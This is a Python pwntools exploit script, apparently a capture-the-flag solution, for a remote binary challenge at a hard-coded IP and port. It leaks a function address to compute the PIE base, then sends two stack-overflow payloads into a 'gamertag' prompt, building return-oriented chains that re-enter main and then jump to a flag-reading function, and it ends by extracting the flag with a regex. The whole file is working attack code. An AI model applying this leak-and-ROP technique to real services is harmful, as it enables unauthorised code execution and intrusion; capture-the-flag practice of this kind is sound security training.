#!/usr/bin/env python3
"""mlg exploit: leak PIE via doge, overflow gamertag (menu 420), re-enter main
to bump the counter, then ROP to the flag function."""
from pwn import *

context.log_level = 'info'

DOG = 0x1387      # doge function (leaked)
MAIN = 0x164b     # real main: increments counter 0x4058 then menu loop
WIN = 0x158c      # flag reader: requires [0x4058] > 1
RET = 0x16e0      # ret gadget (.fini)
OFF = 40          # 32 buf + 8 saved rbp

io = remote('134.209.144.148', 7834)

# 1) doge leak
io.sendlineafter(b'otion:', b'2')
io.sendlineafter(b'yes or no', b'yes')
io.recvuntil(b'AAAAAAAAAAAAAAA')
leak = int(io.recvline().strip(), 16)
base = leak - DOG
log.success(f'doge fn @ {hex(leak)} -> PIE base {hex(base)}')
assert base & 0xfff == 0, 'PIE base not page aligned!'

# 2) 420 overflow -> call main again (counter 0x4058: 1 -> 2)
io.sendlineafter(b'otion:', b'420')
io.recvuntil(b'gamertag:')
payload = b'A' * OFF + p64(base + RET) + p64(base + MAIN)
io.send(payload)

# 3) 420 again -> ROP to win function
io.sendlineafter(b'otion:', b'420')
io.recvuntil(b'gamertag:')
payload = b'A' * OFF + p64(base + RET) + p64(base + WIN)
io.send(payload)

out = io.recvall(timeout=10).decode(errors='replace')
print(out)
import re
m = re.search(r'cruX\w*\{[^}]*\}', out)
if m:
    log.success(f'FLAG: {m.group(0)}')
else:
    log.warning('no flag pattern found')
